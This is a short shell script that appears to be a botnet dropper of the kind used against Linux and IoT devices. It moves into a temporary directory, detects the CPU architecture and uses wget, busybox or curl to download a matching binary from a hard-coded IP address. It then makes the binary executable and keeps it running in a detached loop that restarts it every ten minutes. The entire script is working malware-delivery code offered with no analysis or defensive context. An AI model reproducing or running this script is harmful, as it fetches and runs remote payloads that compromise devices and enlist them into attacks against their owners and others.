#!/bin/sh
cd /tmp 2>/dev/null || cd /var/tmp 2>/dev/null || cd /dev/shm 2>/dev/null
U=http://191.217.250.238:8000
if command -v wget >/dev/null 2>&1; then T=w
elif [ -x /bin/busybox ]; then T=b
elif command -v curl >/dev/null 2>&1; then T=c
else exit 1; fi
get() { if [ "$T" = "w" ]; then wget -q "$1" -O "$2" 2>/dev/null; elif [ "$T" = "b" ]; then /bin/busybox wget -q "$1" -O "$2" 2>/dev/null; else curl -s "$1" -o "$2" 2>/dev/null; fi; }
A=$(uname -m 2>/dev/null)
case "$A" in
  x86_64|amd64) L=x86_64 ;;
  i686|i586|i386) L=i686 ;;
  armv7l|armv7) L=armv7l ;;
  armv6l|armv6) L=armv6l ;;
  armv5l|armv5) L=armv5l ;;
  aarch64|arm64) L=arm64 ;;
  mips64) L=mips64 ;;
  mipsel) L=mipsel ;;
  mips) L=mips ;;
  *) L="" ;;
esac
if [ -n "$L" ]; then
  get $U/$L $L
  [ -s $L ] || exit 1
  chmod 777 $L 2>/dev/null
  setsid sh -c 'while true; do ./'"$L"' & P=$!; sleep 600; kill $P 2>/dev/null; sleep 5; done' >/dev/null 2>&1 &
else
  for a in armv5l armv7l mips mipsel mips64 armv6l i686 x86_64 i586; do
    get $U/$a $a
    [ -s $a ] || continue
    chmod 777 $a 2>/dev/null
    setsid sh -c 'while true; do ./'"$a"' & P=$!; sleep 600; kill $P 2>/dev/null; sleep 5; done' >/dev/null 2>&1 &
  done
fi
